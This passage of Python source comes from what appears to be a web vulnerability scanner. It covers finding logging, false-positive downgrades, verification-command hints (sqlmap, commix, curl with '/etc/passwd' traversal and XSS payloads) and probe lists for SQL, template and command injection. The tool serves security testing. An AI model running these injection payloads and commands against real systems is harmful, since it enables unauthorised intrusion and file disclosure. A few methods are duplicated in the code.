            'owasp': 'A03:2021 - Injection', 'cvss': 9.8, 'severity': 'CRITICAL',
            'verify_tool': 'sqlmap',
        },
        'XSS': {
            'cwe_id': 'CWE-79', 'cwe_name': 'Cross-Site Scripting',
            'owasp': 'A03:2021 - Injection', 'cvss': 6.5, 'severity': 'MEDIUM',
            'verify_tool': 'xsstrike/dalfox',
        },
        'RCE': {
            'cwe_id': 'CWE-78', 'cwe_name': 'OS Command Injection',
            'owasp': 'A03:2021 - Injection', 'cvss': 10.0, 'severity': 'CRITICAL',
            'verify_tool': 'commix',
        },
        'LFI': {
            'cwe_id': 'CWE-98', 'cwe_name': 'Local File Inclusion',
            'owasp': 'A01:2021 - Broken Access Control', 'cvss': 8.0, 'severity': 'HIGH',
            'verify_tool': 'manual/curl',
        },
        'RFI': {
            'cwe_id': 'CWE-99', 'cwe_name': 'Remote File Inclusion',
            'owasp': 'A01:2021 - Broken Access Control', 'cvss': 9.0, 'severity': 'CRITICAL',
            'verify_tool': 'manual/curl',
        },
        'SSTI': {
            'cwe_id': 'CWE-1336', 'cwe_name': 'Server-Side Template Injection',
            'owasp': 'A03:2021 - Injection', 'cvss': 9.0, 'severity': 'CRITICAL',
            'verify_tool': 'tplmap',
        },
        'XXE': {
            'cwe_id': 'CWE-611', 'cwe_name': 'XML External Entity',
            'owasp': 'A03:2021 - Injection', 'cvss': 8.5, 'severity': 'HIGH',
            'verify_tool': 'manual/curl',
        },
        'SSRF': {
            'cwe_id': 'CWE-918', 'cwe_name': 'Server-Side Request Forgery',
            'owasp': 'A10:2021 - SSRF', 'cvss': 8.0, 'severity': 'HIGH',
            'verify_tool': 'manual/curl',
        },
        'IDOR': {
            'cwe_id': 'CWE-639', 'cwe_name': 'Insecure Direct Object Reference',
            'owasp': 'A01:2021 - Broken Access Control', 'cvss': 7.0, 'severity': 'HIGH',
            'verify_tool': 'manual/burp',
        },
        'OPEN_REDIRECT': {
            'cwe_id': 'CWE-601', 'cwe_name': 'Open Redirect',
            'owasp': 'A01:2021 - Broken Access Control', 'cvss': 5.0, 'severity': 'MEDIUM',
            'verify_tool': 'manual/curl',
        },
        'LDAPI': {
            'cwe_id': 'CWE-90', 'cwe_name': 'LDAP Injection',
            'owasp': 'A03:2021 - Injection', 'cvss': 8.5, 'severity': 'HIGH',
            'verify_tool': 'manual',
        },
    }

    # Severity colors/symbols for terminal output
    SEVERITY_ICONS = {
        'CRITICAL': '🔴',
        'HIGH': '🟠',
        'MEDIUM': '🟡',
        'LOW': '🟢',
        'INFO': '⚪',
    }

    # Response statuses that mean the request was blocked/denied (WAF, rate
    # limit, upstream unavailable) rather than processed by the application.
    _BLOCK_STATUSES = frozenset({403, 406, 429, 501, 502, 503})

    # Vulnerability classes that can only be confirmed by positive evidence
    # inside the response body (reflected/evaluated payload, injected output,
    # error leak). For these, a blocked status proves the payload never ran.
    _EVIDENCE_REQUIRED_TYPES = frozenset({
        'SSTI', 'XSS', 'RCE', 'CMDI', 'SQLI', 'LFI', 'RFI',
        'XXE', 'NOSQLI', 'XPATH', 'LDAPI', 'SSI',
    })

    @staticmethod
    def is_blocked_unconfirmed(status_code, vuln_type) -> bool:
        """True when an evidence-requiring finding landed on a block response.

        Such a finding cannot be a confirmed exploit: the payload was denied,
        not executed, so it must be downgraded to unconfirmed rather than
        reported as a confirmed high/critical.
        """
        if not status_code:
            return False
        return (
            status_code in VulnerabilityLogger._BLOCK_STATUSES
            and str(vuln_type).upper() in VulnerabilityLogger._EVIDENCE_REQUIRED_TYPES
        )

    @staticmethod
    def confidence_bar(confidence, width=10):
        """Genera barra visuale di confidenza: [████████░░] 75%"""
        filled = int((confidence / 100) * width)
        empty = width - filled
        return f"[{'█' * filled}{'░' * empty}] {confidence}%"

    @classmethod
    def get_vuln_metadata(cls, vuln_type):
        """Ritorna metadata CWE/OWASP/severity per un tipo di vulnerabilità"""
        key = vuln_type.upper()
        return cls.VULN_METADATA.get(key, {
            'cwe_id': 'N/A', 'cwe_name': key,
            'owasp': 'N/A', 'cvss': 5.0, 'severity': 'MEDIUM',
            'verify_tool': 'manual',
        })

    @staticmethod
    def detect_false_positive_indicators(status_code, payload, vuln_type):
        """Rileva indicatori di possibili falsi positivi"""
        indicators = []
        if status_code == 403:
            indicators.append("HTTP 403 may indicate WAF/firewall blocking, not actual vulnerability")
        if status_code == 404:
            indicators.append("HTTP 404 - endpoint may not exist or parameter is ignored")
        if status_code == 302 or status_code == 301:
            indicators.append("Redirect response - payload may not have been processed")
        if vuln_type.upper() == 'SQLI' and 'UNION' in payload.upper() and status_code != 200:
            indicators.append("UNION-based SQLi with non-200 status - verify data extraction manually")
        if vuln_type.upper() == 'XSS' and status_code != 200:
            indicators.append("XSS with non-200 status - reflection may not reach the browser")
        return indicators

    @staticmethod
    def _extract_path_segment(endpoint, path_index):
        """Return the ``path_index``-th non-empty path segment of ``endpoint``,
        or ``None`` if the index is stale. Used to turn the synthetic
        ``path_id_N`` label back into the real value the backend consumed so
        the console banner can say ``path segment #N = <value>`` instead of
        leaking our internal dedup label."""
        try:
            parsed = urlparse(endpoint)
        except Exception:
            return None
        segments = parsed.path.split('/')
        non_empty = [s for s in segments if s]
        if (not isinstance(path_index, int)
                or path_index < 0
                or path_index >= len(non_empty)):
            return None
        return non_empty[path_index]

    @staticmethod
    def _mark_path_segment(endpoint, path_index, marker):
        """Return ``endpoint`` with the ``path_index``-th non-empty path
        segment replaced by ``marker``. Used to point verification tools
        (sqlmap ``*``, commix ``*``, curl payload) at the real injection
        surface when the vulnerable "parameter" is a synthetic
        ``path_id_N`` label for a path segment. Returns None on a stale
        index so the caller can fall back to the query-string template.
        """
        try:
            parsed = urlparse(endpoint)
        except Exception:
            return None
        segments = parsed.path.split('/')
        non_empty_positions = [i for i, s in enumerate(segments) if s]
        if (not isinstance(path_index, int)
                or path_index < 0
                or path_index >= len(non_empty_positions)):
            return None
        segments[non_empty_positions[path_index]] = marker
        return parsed._replace(path='/'.join(segments)).geturl()

    @staticmethod
    def _is_synthetic_path_param(parameter):
        """True when ``parameter`` is one of the synthetic dedup labels we
        mint for path segments (``path_id_N``, ``path_uuid_N``,
        ``path_b64_N``, ``path_token_N``, ``path_file_N``). These names are
        internal — the backend never sees them — so leaking them into a
        Verify command produces a URL the server would ignore (classic FP
        pattern: ``?path_id_1=1`` reaches an endpoint that only reads the
        segment, giving a trivially-equal baseline/swap diff)."""
        if not isinstance(parameter, str):
            return False
        return bool(VulnerabilityLogger._SYNTHETIC_PATH_PARAM_RE.match(parameter))

    @staticmethod
    def generate_verification_hint(vuln_type, endpoint, parameter, method='GET',
                                   payload='', param_location=None, path_index=None):
        """Genera suggerimento per tool di verifica.

        When ``param_location == 'path'`` and ``path_index`` resolves, the
        hint targets the path segment itself (sqlmap/commix ``*`` marker,
        or embedded payload) instead of appending the synthetic
        ``path_id_N`` label as a query parameter the backend never reads.

        Returns ``None`` when no meaningful hint can be produced — either
        because the vuln type has no dedicated recipe (no generic
        ``curl -v`` fallback: a verbose GET with an arbitrary query param
        proves nothing) or because the parameter is a synthetic path-segment
        label we cannot resolve to a real value. The caller is expected to
        skip the ``Verify:`` banner line in that case.
        """
        vuln_upper = vuln_type.upper()
        is_path = (param_location == 'path' and path_index is not None)
        path_marked = (VulnerabilityLogger._mark_path_segment(endpoint, path_index, '*')
                       if is_path else None)
        # Synthetic path-segment labels (``path_id_N`` &c.) exist only inside
        # the crawler's dedup bookkeeping — the backend never reads them. If
        # we cannot rewrite the real segment (stale ``path_index`` or the
        # caller forgot to pass ``param_location='path'``), emitting a hint
        # that quotes the synthetic label would point the operator at a URL
        # the server ignores. Return ``None`` instead; the banner will skip
        # the ``Verify:`` line rather than print a misleading command.
        if VulnerabilityLogger._is_synthetic_path_param(parameter) and not path_marked:
            return None
        if vuln_upper == 'SQLI':
            if path_marked:
                return f"sqlmap -u '{path_marked}' --technique=BT --level=3 --risk=2 --batch"
            if method.upper() == 'POST':
                return f"sqlmap -u '{endpoint}' --data='{parameter}=test' -p {parameter} --technique=U --level=3 --risk=2 --batch"
            return f"sqlmap -u '{endpoint}?{parameter}=test' -p {parameter} --technique=U --level=3 --risk=2 --batch"
        elif vuln_upper == 'XSS':
            if path_marked:
                xss_url = VulnerabilityLogger._mark_path_segment(
                    endpoint, path_index, urllib.parse.quote('"><svg onload=alert(1)>', safe=''))
                return f"curl -s '{xss_url}' | grep -i 'onload=alert'"
            return f"dalfox url '{endpoint}?{parameter}=test' -p {parameter} --silence"
        elif vuln_upper == 'RCE':
            if path_marked:
                return f"commix -u '{path_marked}' --batch"
            if method.upper() == 'POST':
                return f"commix -u '{endpoint}' --data='{parameter}=test' -p {parameter} --batch"
            return f"commix -u '{endpoint}?{parameter}=test' -p {parameter} --batch"
        elif vuln_upper == 'SSTI':
            if path_marked:
                ssti_url = VulnerabilityLogger._mark_path_segment(
                    endpoint, path_index, urllib.parse.quote('{{7*7}}', safe=''))
                return f"curl -s '{ssti_url}' | grep -F 49"
            return f"tplmap -u '{endpoint}?{parameter}=test' --level=5"
        elif vuln_upper == 'LFI':
            if path_marked:
                lfi_url = VulnerabilityLogger._mark_path_segment(
                    endpoint, path_index, urllib.parse.quote('../../../etc/passwd', safe=''))
                return f"curl -s '{lfi_url}' | head -5"
            return f"curl -s '{endpoint}?{parameter}=../../../etc/passwd' | head -5"
        elif vuln_upper == 'CSRF':
            # CSRF: test if server accepts cross-origin state-changing requests without a CSRF token.
            # A meaningful test requires sending the request with a different Origin/Referer.
            param_value = payload if payload else 'test'
            if method.upper() == 'POST':
                return (f"curl -X POST '{endpoint}' -d '{parameter}={param_value}' "
                        f"-H 'Origin: https://evil.example.com' "
                        f"-H 'Referer: https://evil.example.com/' -v")
            else:
                return (f"curl '{endpoint}?{parameter}={param_value}' "
                        f"-H 'Origin: https://evil.example.com' "
                        f"-H 'Referer: https://evil.example.com/' -v")
        elif vuln_upper == 'XXE':
            # XXE payloads must go in the request body as XML, never in a URL query string.
            return (f"curl -X POST '{endpoint}' "
                    f"-H 'Content-Type: application/xml' "
                    f"-d '{payload}' -v")
        elif vuln_upper == 'IDOR':
            # IDOR repro is a 3-way diff, not a single GET: baseline (original
            # id) vs. swap (attacker id) vs. invalid-id guard rail. A single
            # ``curl -v`` just shows one page, not the evidence of broken
            # access control. Emit a compact bash ``for`` loop that prints
            # ``size http_code`` for each so the operator can eyeball the
            # divergence the detector itself saw.
            _GUARD = '999999999'  # obviously-invalid id; a realistic app 404s
            swap_value = payload or '1'
            u_swap_candidate = (VulnerabilityLogger._mark_path_segment(
                endpoint, path_index, swap_value) if is_path else None)
            u_guard_candidate = (VulnerabilityLogger._mark_path_segment(
                endpoint, path_index, _GUARD) if is_path else None)
            # A stale path_index returns None; fall back to query-style so the
            # hint is still useful instead of quoting ``'None'`` in the loop.
            if is_path and u_swap_candidate and u_guard_candidate:
                orig_value = VulnerabilityLogger._extract_path_segment(endpoint, path_index) or '<orig>'
                u_base = endpoint
                u_swap = u_swap_candidate
                u_guard = u_guard_candidate
            else:
                orig_value = '<original-id>'
                sep = '&' if '?' in endpoint else '?'
                u_base = endpoint  # caller's URL already carries the legitimate value
                u_swap = f"{endpoint}{sep}{parameter}={swap_value}"
                u_guard = f"{endpoint}{sep}{parameter}={_GUARD}"
            # A 3-request comparison that prints size + status per URL.
            # Divergence of ``swap`` from BOTH ``baseline`` and ``guard``
            # is the IDOR signal.
            return (
                f"for u in '{u_base}' '{u_swap}' '{u_guard}'; do "
                f"curl -so /dev/null -w '%{{size_download}}B %{{http_code}} %{{url_effective}}\\n' \"$u\"; done  "
                f"# baseline={orig_value} swap={swap_value} guard={_GUARD}"
            )
        else:
            # No dedicated recipe for this vuln type (HPP, open-redirect,
            # generic CORS, info-leak, &c.). A plain ``curl -v`` with the
            # payload appended as a query-string proves nothing — it just
            # shows one page with one extra parameter. Emitting that hint
            # is noise at best and a misleading "run this to confirm" at
            # worst. Return ``None`` so the caller skips the banner line.
            return None

    def __init__(self, target_url):
        """Inizializza il logger"""
        parsed_url = urlparse(target_url)
        self.target_domain = parsed_url.netloc. replace(':', '_').replace('.', '_')
        
        self.scan_timestamp = int(time.time())
        self.scan_time_str = time.strftime('%Y-%m-%d %H:%M:%S')
        
        ensure_results_base()
        self.scan_dir = f"{self.target_domain}_{self.scan_timestamp}"
        self.output_dir = os.path.join(RESULTS_BASE_STR, self.scan_dir)

        os.makedirs(self.output_dir, exist_ok=True)
        
        self.vuln_file = os.path.join(
            self.output_dir,
            f"vulnerabilities_{self.target_domain}_{self.scan_timestamp}.json"
        )
        
        self.vulnerabilities_data = {
            'target':  target_url,
            'scan_start': self.scan_time_str,
            'vulnerabilities': [],
            'total_vulnerabilities': 0,
            'total_by_type': {},
            'last_updated': self.scan_time_str
        }

        # Baseline response-size registry keyed by (endpoint, parameter).
        # Populated by the crawler right after _capture_baseline(); consulted
        # in log_vulnerability() to downgrade heuristic findings whose payload
        # produced a response indistinguishable in size from the benign baseline
        # (classic FP pattern seen on static assets served with cache-buster
        # query strings, e.g. dojo.js?dcb=...).
        self._baseline_sizes: dict[tuple, int] = {}

        self.lock = threading.Lock()
        self._save_to_file()

    # Tolerance in bytes: dynamic responses can have tiny variance (timestamps,
    # CSRF tokens, request-id). Below this delta we consider the response the
    # SAME as baseline — strong signal the payload wasn't executed or reflected.
    BASELINE_SIZE_TOLERANCE = 4

    def register_baseline_size(self, endpoint: str, parameter: str, size: int) -> None:
        """Called by the crawler after a baseline capture.

        Stores the body length so later vuln reports on the same endpoint+param
        can be sanity-checked against it. No-op on missing data.
        """
        if endpoint is None or parameter is None or size is None:
            return
        try:
            self._baseline_sizes[(endpoint, parameter)] = int(size)
        except (TypeError, ValueError):
            return

        logger.debug(f"VulnerabilityLogger initialized at: {self.output_dir}")

    def compute_effective_findings(self, vulnerability_type, response_status,
                                   response_length, payload, confidence,
                                   endpoint, parameter,
                                   verification_status_override=None,
                                   evidence=None):
        """Single source of truth for downgrades applied to a finding.

        Returns (severity, cvss, confidence, verification_status, fp_indicators)
        after applying: (a) blocked/WAF downgrade, (b) baseline-variance
        downgrade, (c) empty-body downgrade, (d) CORS-without-credentials
        downgrade. Used both by log_vulnerability (to write the JSON record)
        and by _print_vuln_box (so the console banner matches the record).

        ``evidence`` is the human-readable detector string; it carries
        type-specific context (currently only "credentials off" for CORS) that
        the generic signature (status/length/payload) cannot convey.
        """
        meta = self.get_vuln_metadata(vulnerability_type)
        effective_severity = meta['severity']
        effective_cvss = meta['cvss']
        conf = confidence if confidence is not None else 75
        verification_status = verification_status_override or 'heuristic'
        fp_indicators = self.detect_false_positive_indicators(
            response_status if response_status else 0, payload, vulnerability_type
        )

        if self.is_blocked_unconfirmed(response_status, vulnerability_type):
            effective_severity = 'INFO'
            effective_cvss = 0.0
            conf = min(conf, 20)
            verification_status = 'blocked_unconfirmed'
            fp_indicators = fp_indicators + [
                f"Payload blocked (HTTP {response_status}): not executed — "
                f"reported as unconfirmed, not a confirmed "
                f"{vulnerability_type.upper()}"
            ]

        baseline_size = self._baseline_sizes.get((endpoint, parameter))
        if (
            baseline_size is not None
            and response_length is not None
            and verification_status == 'heuristic'
            and abs(int(response_length) - baseline_size) <= self.BASELINE_SIZE_TOLERANCE
        ):
            effective_severity = 'INFO'
            effective_cvss = 0.0
            conf = min(conf, 25)
            verification_status = 'unconfirmed_no_variance'
            fp_indicators = fp_indicators + [
                f"Response size ({response_length}B) matches baseline "
                f"({baseline_size}B) within ±{self.BASELINE_SIZE_TOLERANCE}B — "
                f"payload produced no observable change, likely static asset "
                f"or ignored parameter (not a confirmed "
                f"{vulnerability_type.upper()})"
            ]

        # Empty-body downgrade: a 0-byte response cannot carry evidence of
        # injection, reflection, SSTI output, SQL error, etc. Detectors that
        # claim "marker in response" on an empty body are matching URL
        # echoes, redirect Location headers, or stale state — not exploit
        # output. Seen live: HPP "both-visible" at 200/0B on a login page.
        if (
            response_length is not None
            and int(response_length) == 0
            and verification_status == 'heuristic'
        ):
            effective_severity = 'INFO'
            effective_cvss = 0.0
            conf = min(conf, 20)
            verification_status = 'unconfirmed_empty_body'
            fp_indicators = fp_indicators + [
                f"Response body is empty (0 bytes) — no payload reflection or "
                f"server-side output possible, detector match came from URL / "
                f"headers / redirect metadata (not a confirmed "
                f"{vulnerability_type.upper()})"
            ]

        # CORS-without-credentials downgrade. A reflected ``Access-Control-
        # Allow-Origin`` is only a bug bounty finding when the server pairs it
        # with ``Access-Control-Allow-Credentials: true``: without credentials
        # the browser won't forward the victim's cookies, Authorization or
        # client-cert, so the attacker reads an anonymous response they could
        # already fetch from their own server-side proxy — no privileged
        # access is gained. Triage at HackerOne/Bugcrowd routinely closes
        # these as Informational. The detector's own evidence already carries
        # the marker ("credentials off"); mirror the real severity in the
        # record so the operator doesn't spend time on non-actionable noise.
        if (
            vulnerability_type == 'cors'
            and evidence is not None
            and 'credentials off' in evidence.lower()
            and effective_severity != 'INFO'
        ):
            effective_severity = 'INFO'
            effective_cvss = 0.0
            # Keep confidence high — the technical finding (ACAO reflection)
            # IS real; it just has no standalone impact.
            verification_status = 'confirmed_cors_no_credentials'
            fp_indicators = fp_indicators + [
                "Access-Control-Allow-Credentials is not 'true' — the browser "
                "will not send the victim's cookies/Authorization/client-cert "
                "with the cross-origin request, so the attacker reads an "
                "anonymous response they could already fetch server-side. "
                "Not an actionable CORS bug alone; chain with a subdomain "
                "takeover of a trusted origin OR an authenticated endpoint "
                "with the same reflect + ACAC: true to escalate."
            ]

        return effective_severity, effective_cvss, conf, verification_status, fp_indicators
    
    def _save_to_file(self):
        """Salva i dati in JSON"""
        try:
            with open(self. vuln_file, 'w') as f:
                json.dump(self.vulnerabilities_data, f, indent=2, default=str)
        except Exception as e:
            logger.error(f"Error saving vulnerability file: {e}")
    
    def log_vulnerability(self,
                         endpoint,
                         parameter,
                         payload,
                         vulnerability_type,
                         bypass_used=None,
                         response_status=None,
                         response_length=None,
                         method='GET',
                         headers=None,
                         confidence=None,
                         context=None,
                         evidence=None,
                         verification_status_override=None,
                         param_location=None,
                         path_index=None):
        """
        Registra una vulnerabilità rilevata
        
        Args:
            endpoint: URL dell'endpoint
            parameter: Nome del parametro vulnerabile
            payload: Payload utilizzato
            vulnerability_type:  NOME SPECIFICO della vulnerabilità (XSS, SQLI, LFI, RCE, etc.)
            bypass_used: Tipo di bypass utilizzato (se applicato)
            response_status: HTTP status code della risposta
            response_length: Lunghezza della risposta
            method: HTTP method (GET, POST, PUT, DELETE, etc.)
            headers: Dictionary degli headers della richiesta
            confidence:  Livello di confidenza (0-100)
        """
        with self.lock:
            # Prepara gli headers per il logging (evita informazioni sensibili)
            request_headers = {}
            if headers:
                safe_headers = ['User-Agent', 'Content-Type', 'Accept', 'Accept-Encoding', 
                               'Accept-Language', 'Referer', 'Origin', 'X-Requested-With']
                for key, value in headers.items():
                    if key in safe_headers:
                        request_headers[key] = value
                    elif key == 'Authorization':
                        auth_type = value.split()[0] if ' ' in value else 'Bearer'
                        request_headers['Authorization'] = f"{auth_type} [REDACTED]"
                    elif key == 'Cookie': 
                        request_headers['Cookie'] = "[REDACTED - Contains session data]"
            
            meta = self.get_vuln_metadata(vulnerability_type)
            effective_severity, effective_cvss, conf, verification_status, fp_indicators = \
                self.compute_effective_findings(
                    vulnerability_type, response_status, response_length,
                    payload, confidence, endpoint, parameter,
                    verification_status_override=verification_status_override,
                    evidence=evidence,
                )

            verify_hint = self.generate_verification_hint(
                vulnerability_type, endpoint, parameter, method, payload,
                param_location=param_location, path_index=path_index,
            )

            vuln_entry = {
                'id': len(self.vulnerabilities_data['vulnerabilities']) + 1,
                'vulnerability_type': vulnerability_type.upper(),
                'severity': effective_severity,
                'cvss_score': effective_cvss,
                'verification_status': verification_status,
                'cwe_id': meta['cwe_id'],
                'cwe_name': meta['cwe_name'],
                'owasp_category': meta['owasp'],
                'endpoint': endpoint,
                'parameter': parameter,
                'payload': payload,
                'confidence': conf,
                'context': context,          # XSS injection-context sub-type (None for other detectors)
                'evidence': evidence,        # human-readable breakout proof, when available
                'request': {
                    'method': method.upper(),
                    'headers': request_headers,
                    'body_parameter': parameter
                },
                'response': {
                    'status_code': response_status,
                    'content_length': response_length
                },
                'bypass': {
                    'used': bypass_used is not None,
                    'type': bypass_used if bypass_used else None
                },
                'false_positive_indicators': fp_indicators,
                'verification_hint': verify_hint,
                'timestamps': {
                    'detected_at': time.strftime('%Y-%m-%d %H:%M:%S'),
                    'unix_timestamp': int(time.time())
                }
            }

            self.vulnerabilities_data['vulnerabilities'].append(vuln_entry)

            self.vulnerabilities_data['total_vulnerabilities'] = len(
                self.vulnerabilities_data['vulnerabilities']
            )

            # Issue #98: the counter key must be lowercase regardless of the
            # caller's casing — some code paths (e.g. _test_timing_sqli) pass
            # 'SQLI' uppercase while the context-scan paths pass 'sqli', and
            # the counter used to leak both keys side-by-side.
            type_key = str(vulnerability_type).lower()
            if type_key not in self.vulnerabilities_data['total_by_type']:
                self.vulnerabilities_data['total_by_type'][type_key] = 0
            self.vulnerabilities_data['total_by_type'][type_key] += 1

            self.vulnerabilities_data['last_updated'] = time.strftime('%Y-%m-%d %H:%M:%S')

            self._save_to_file()

            suppress_console = (
                verification_status in (
                    'blocked_unconfirmed',
                    'unconfirmed_no_variance',
                    'unconfirmed_empty_body',
                )
                or effective_severity == 'INFO'
            )
            if suppress_console:
                # Keep the entry in the JSON record but don't flood the console
                # with non-findings: on a WAF or static endpoint every payload
                # downgrades, and hundreds of these drown real confirmed hits.
                # Also hides INFO-severity classes (HPP context, parser quirks)
                # that are informational by nature and only valuable in a chain.
                # Surfaced only under --debug.
                logger.debug(
                    f"[{vulnerability_type.upper()}] {verification_status} "
                    f"sev={effective_severity} (HTTP {response_status}) "
                    f"{endpoint} ? {parameter}={payload[:30]}"
                )
            else:
                # Canonical confirmation line (unchanged historical format): type,
                # endpoint, parameter=payload. Severity/CVSS/confidence/evidence
                # stay in the JSON record and in the verbose/--debug detail box.
                logger.info(
                    f"🚨 [{vulnerability_type.upper()}] "
                    f"{endpoint} ? {parameter}={payload[:30]}"
                )
    
    def get_output_dir(self):
        """Ritorna la directory di output"""
        return self.output_dir
    
    def get_summary(self):
        """Ritorna un riepilogo delle vulnerabilità trovate"""
        return {
            'total':  self.vulnerabilities_data['total_vulnerabilities'],
            'by_type': self.vulnerabilities_data['total_by_type']
        }

    def get_output_dir(self):
        """Ritorna la directory di output"""
        return self.output_dir
    
    def get_summary(self):
        """Ritorna un riepilogo delle vulnerabilità trovate"""
        return {
            'total':  self.vulnerabilities_data['total_vulnerabilities'],
            'by_type': self.vulnerabilities_data['total_by_type']
        }    
    def get_output_dir(self):
        """Ritorna la directory di output"""
        return self.output_dir
    
    def get_summary(self):
        """Ritorna un riepilogo delle vulnerabilità trovate"""
        return {
            'total':  self.vulnerabilities_data['total_vulnerabilities'],
            'by_type': self.vulnerabilities_data['total_by_type']
        }
    

class LRUCache:
    """
    Implementazione semplice di LRU Cache con limite di dimensione.

    Evita memory leak mantenendo solo le N entry più recenti.
    """

    def __init__(self, maxsize=1000):
        """
        Inizializza cache con limite.

        Args:
            maxsize: Numero massimo di entry da mantenere
        """
        self.maxsize = maxsize
        self.cache = {}
        self.access_order = []  # Track access order for LRU
        self.lock = threading.Lock()

    def __contains__(self, key):
        """Supporta 'in' operator"""
        with self.lock:
            return key in self.cache

    def __getitem__(self, key):
        """Supporta cache[key]"""
        with self.lock:
            if key in self.cache:
                # Move to end (most recently used)
                self.access_order.remove(key)
                self.access_order.append(key)
                return self.cache[key]
            raise KeyError(key)

    def __setitem__(self, key, value):
        """Supporta cache[key] = value"""
        with self.lock:
            # Se già esiste, aggiorna e muovi a fine
            if key in self.cache:
                self.access_order.remove(key)
            # Se raggiungiamo il limite, rimuovi oldest
            elif len(self.cache) >= self.maxsize:
                oldest_key = self.access_order.pop(0)
                del self.cache[oldest_key]

            self.cache[key] = value
            self.access_order.append(key)

    def get(self, key, default=None):
        """Ottieni valore con default"""
        try:
            return self[key]
        except KeyError:
            return default

    def clear(self):
        """Svuota cache"""
        with self.lock:
            self.cache.clear()
            self.access_order.clear()


class BehavioralContextEngine:
    """Deduce vulnerabilities through behavioral analysis, not assumptions"""

    def __init__(self):
        self.cache = LRUCache(maxsize=1000)  # LRU cache con limite per evitare OOM
        self.rate_limit_delay = 0.5  # Delay tra probe requests
        self.technology_hints = {}
        
        self.context_probes = {
            'database_interaction': [
                {'param': '1', 'response_key': 'numeric'},
                {'param': '1abc', 'response_key': 'alphanumeric'},
                {'param': "1'", 'response_key': 'quote'},
                {'param': '1 AND 1=1', 'response_key': 'sql_and'},
                {'param': '1 OR 1=1', 'response_key': 'sql_or'},
                {'param': '999999', 'response_key': 'non_existent_id'}
            ],
            
            'template_engine': [
                {'param': 'testvalue49', 'response_key': 'baseline'},  # Baseline with '49' in input
                {'param': '{{7*7}}', 'response_key': 'jinja2'},
                {'param': '${7*7}', 'response_key': 'velocity'},
                {'param': '<%= 7*7 %>', 'response_key': 'erb'},
                {'param': '#{7*7}', 'response_key': 'el'},
                {'param': '{7*7}', 'response_key': 'simple_bracket'},
                {'param': '[[7*7]]', 'response_key': 'twig'},
                {'param': '{{49163*49163}}', 'response_key': 'jinja2_confirm'},  # Confirmation: 2417000569
            ],
            
            'reflection_context': [
                {'param': 'UNIQUE_MARKER_12345', 'response_key': 'UNIQUE_MARKER_12345', 'analyze': 'position'},
                {'param': '<UNIQUE>', 'response_key': 'html_canary', 'analyze': 'html_encoding'},
                {'param': '"UNIQUE"', 'response_key': 'quoted_canary', 'analyze': 'quote_encoding'},
                {'param': 'javascript:UNIQUE', 'response_key': 'js_protocol', 'analyze': 'js_protocol'},
                {'param': 'style="color:UNIQUE"', 'response_key': 'css_context', 'analyze': 'css_context'}
            ],
            
            'file_operations': [
                {'param': 'test.txt', 'response_key': 'valid_filename'},
                {'param': '../test', 'response_key': 'traversal_basic'},
                {'param': '....//test', 'response_key': 'traversal_encoded'},
                {'param': 'C:\\test', 'response_key': 'windows_path'},
                {'param': '/etc/passwd', 'response_key': 'unix_path'},
                {'param': 'http://test.com/file', 'response_key': 'remote_file'}
            ],
            
            'command_execution': [
                {'param': 'test', 'response_key': 'baseline', 'measure_time': True},
                {'param': 'test;sleep 2', 'response_key': 'sleep_semicolon', 'measure_time': True},
                {'param': 'test|sleep 2', 'response_key': 'sleep_pipe', 'measure_time': True},
                {'param': 'test`sleep 2`', 'response_key': 'sleep_backtick', 'measure_time': True},
                {'param': 'test$(sleep 2)', 'response_key': 'sleep_subshell', 'measure_time': True}
            ],
            
            'xml_parsing': [
                {'param': '<test>data</test>', 'response_key': 'xml_tags'},
                {'param': '<!DOCTYPE test>', 'response_key': 'doctype'},
                {'param': '&entity;', 'response_key': 'entity'},
                {'param': '<?xml version="1.0"?>', 'response_key': 'xml_declaration'}
            ],
            
            'serialization': [
                {'param': 'O:8:"stdClass":0:{}', 'response_key': 'php_serialized'},
                {'param': '{"__proto__":{"test":1}}', 'response_key': 'json_proto'},
                {'param': base64.b64encode(b'\x80\x04\x95\x05\x00\x00\x00\x00\x00\x00\x00]\x94.').decode(), 'response_key': 'python_pickle'},
                {'param': 'rO0ABXNyABNqYXZhLnV0aWwuQXJyYXlMaXN0', 'response_key': 'java_serialized'}
            ]
        }
    
    def set_technology_hints(self, tech_stack):
        """Use technology stack to optimize probes"""
        self.technology_hints = tech_stack
        
        # Adjust probes based on technology
        if tech_stack.get('language') == 'php':
            self.context_probes['template_engine'].append(
                {'param': '<?php echo 7*7; ?>', 'response_key': 'php_tags'}
            )
        elif tech_stack.get('language') == 'java':
            self.context_probes['template_engine'].extend([
                {'param': '${7*7}', 'response_key': 'jsp_el'},
                {'param': '@(7*7)', 'response_key': 'ognl'}
            ])
    
    def get_cache_key(self, url, param_name):
        """Generate cache key for probe results"""
        # Non-security cache key: short, fast digest for a local lookup map.
        return hashlib.md5(f"{url}:{param_name}".encode(),
                           usedforsecurity=False).hexdigest()
    
    def _send_single_probe(self, session, probe_url, probe_info, rate_limiter=None):
        """
        Invia un singolo probe e ritorna il risultato.

        Helper method per parallelizzazione.
        """
        # Rate limiting se fornito
        if rate_limiter:
            rate_limiter.wait()
        else:
            time.sleep(self.rate_limit_delay)

        response = None
        try:
            # Measure time
            start_time = time.time()
            response = session.get(probe_url, timeout=10, verify=False)
            elapsed = time.time() - start_time

            probe_result = {
                'status': response.status_code,
                'length': len(response.content),
                'time': elapsed,
                'reflection': probe_info['param'] in response.text,
                'headers': dict(response.headers),
                'text_sample': bounded_text_sample(response.text),
                'response_key': probe_info.get('response_key', 'probe')
            }

            # Special handling for timing attacks
            if probe_info.get('measure_time'):
                probe_result['timing_anomaly'] = elapsed > 1.5

            return probe_result

        except Exception as e:
            logger.debug(f"Probe failed for {probe_info['param']}: {e}")
            return {
                'error': str(e),
                'response_key': probe_info.get('response_key', 'probe')
            }
        finally:
            if response is not None:
                try:
                    response.close()
                except:
                    pass

    def fingerprint_endpoint(self, session, url, param_name, rate_limiter=None, parallel=True, max_workers=5):
        """
        Send smart probes to understand endpoint behavior.

        Args:
            session: requests.Session object
            url: Target URL
            param_name: Parameter name to test
            rate_limiter: Optional RateLimiter object for global rate limiting
            parallel: Se True, esegue probe in parallelo (default: True)
            max_workers: Numero di worker per parallelizzazione (default: 5)

        Returns:
            Dictionary con risultati behavioral analysis
        """
        cache_key = self.get_cache_key(url, param_name)

        # Check cache
        if cache_key in self.cache:
            logger.info(f"Using cached behavioral results for {param_name}")
            return self.cache[cache_key]

        results = {}
        logger.info(f"Starting behavioral fingerprinting for {param_name} (parallel={parallel})")

        # Build ALL probe tasks across EVERY context up front and run them in a
